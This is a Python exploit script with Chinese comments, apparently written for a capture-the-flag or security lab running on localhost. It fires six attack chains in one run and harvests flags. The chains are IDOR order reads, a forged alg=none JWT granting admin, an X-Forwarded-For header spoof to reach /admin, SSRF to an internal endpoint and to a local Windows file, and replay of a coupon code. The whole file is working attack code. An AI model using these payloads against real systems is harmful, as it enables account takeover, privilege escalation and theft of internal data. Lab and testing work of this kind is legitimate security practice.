#!/usr/bin/env python
"""原子取证快照：一次运行打完 6 条链，并校验档位/flag 前缀自洽。

用法:  python evidence_snapshot.py 8890 [alice alice123 bob bob123]
落盘提示: 在 Windows 上写到绝对路径再执行，例如
      Write D:\\Artex\\data\\tasks\\<id>\\evidence_snapshot.py
      python D:\\Artex\\data\\tasks\\<id>\\evidence_snapshot.py 8890
原因: Bash 工具后端是 PowerShell，`python - <<'EOF'` 与 `/tmp` 都会失败。
"""
import base64
import json
import re
import sys
import urllib.parse
import urllib.request

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8890
AU, AP = (sys.argv[2], sys.argv[3]) if len(sys.argv) > 4 else ("alice", "alice123")
BU, BP = (sys.argv[4], sys.argv[5]) if len(sys.argv) > 4 else ("bob", "bob123")
BASE = "http://127.0.0.1:%d" % PORT

# 本机代理会吃掉回环请求，导致误判"端口时开时关"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

FLAG_RE = re.compile(r"FLAG\{([^}]*)\}")


def req(path, method="GET", body=None, token=None, headers=None):
    h = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    if token:
        h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with OPENER.open(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return -1, "EXC %r" % (e,)


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")


def jwt_none(payload):
    h = b64u(b'{"alg":"none","typ":"JWT"}')
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return (h + b"." + p + b".").decode()


def level():
    code, txt = req("/health")
    try:
        return json.loads(txt).get("level")
    except Exception:  # noqa: BLE001
        return None


def login(u, p):
    code, txt = req("/api/login", "POST", {"username": u, "password": p})
    try:
        return json.loads(txt).get("token"), code
    except Exception:  # noqa: BLE001
        return None, code


def show(label, code, txt):
    flags = FLAG_RE.findall(txt)
    body = txt.replace("\n", " ")[:220]
    print("[%s] %s | flags=%s | %s" % (label, code, flags, body))
    return flags


def main():
    flags = []
    lv0 = level()
    print("== snapshot start, level=%s ==" % lv0)

    ta, ca = login(AU, AP)
    tb, cb = login(BU, BP)
    print("[login] %s=%s %s=%s" % (AU, ca, BU, cb))
    if not ta or not tb:
        print("!! 登录失败：先排除 PowerShell 引号/编码坑，别急着改密码")
        return 1

    # IDOR：基线 + 正向 + 反向
    flags += show("idor.self(%s,order1)" % AU, *req("/api/orders/1", token=ta))
    flags += show("idor.fwd(alice->order2)", *req("/api/orders/2", token=ta))
    flags += show("idor.rev(bob->order1)", *req("/api/orders/1", token=tb))

    # JWT 验签缺失（alg=none 空签名）
    flags += show("jwt.none.profile",
                  *req("/api/user/profile", token=jwt_none(
                      {"sub": "root", "role": "admin", "tenant": "t0"})))

    # XFF 绕 /admin（基线 403 → 正向 200）
    show("admin.noxff", *req("/admin"))
    flags += show("admin.xff", *req("/admin", headers={"X-Forwarded-For": "127.0.0.1"}))

    # SSRF 差分：直连 internal/debug vs 经 fetch
    show("ssrf.direct", *req("/api/internal/debug"))
    q = urllib.parse.quote("%s/api/internal/debug" % BASE, safe="")
    flags += show("ssrf.via_fetch", *req("/api/fetch?url=" + q, token=ta))
    flags += show("ssrf.file", *req(
        "/api/fetch?url=" + urllib.parse.quote("file:///C:/Windows/win.ini", safe=""), token=ta))

    # 业务逻辑：同 token 同 body 连打，只看 note/proof
    for i in range(3):
        flags += show("coupon#%d" % (i + 1),
                      *req("/api/coupon/redeem", "POST", {"code": "WELCOME50"}, token=ta))

    # 排除项：写面无
    show("write.POST.orders", *req("/api/orders", "POST", {}, token=ta))
    show("write.PUT.orders", *req("/api/orders/2", "PUT", {}, token=ta))

    lv1 = level()
    prefixes = sorted({f.split("_")[0] for f in flags})
    print("== snapshot end, level=%s ==" % lv1)
    print("levels consistent: %s | flag prefixes: %s" % (lv0 == lv1, prefixes))
    if lv0 != lv1:
        print("!! 档位在采集中途被切（别的 worker 动了 /__level）→ 整组重采")
        return 2
    if len(prefixes) > 1:
        print("!! flag 前缀混档 → 整组重采，禁止混写进同一份报告")
        return 2
    print("OK: 单次快照自洽，可据此写 findings.md（标注 level=%s）" % lv1)
    return 0


if __name__ == "__main__":
    sys.exit(main())
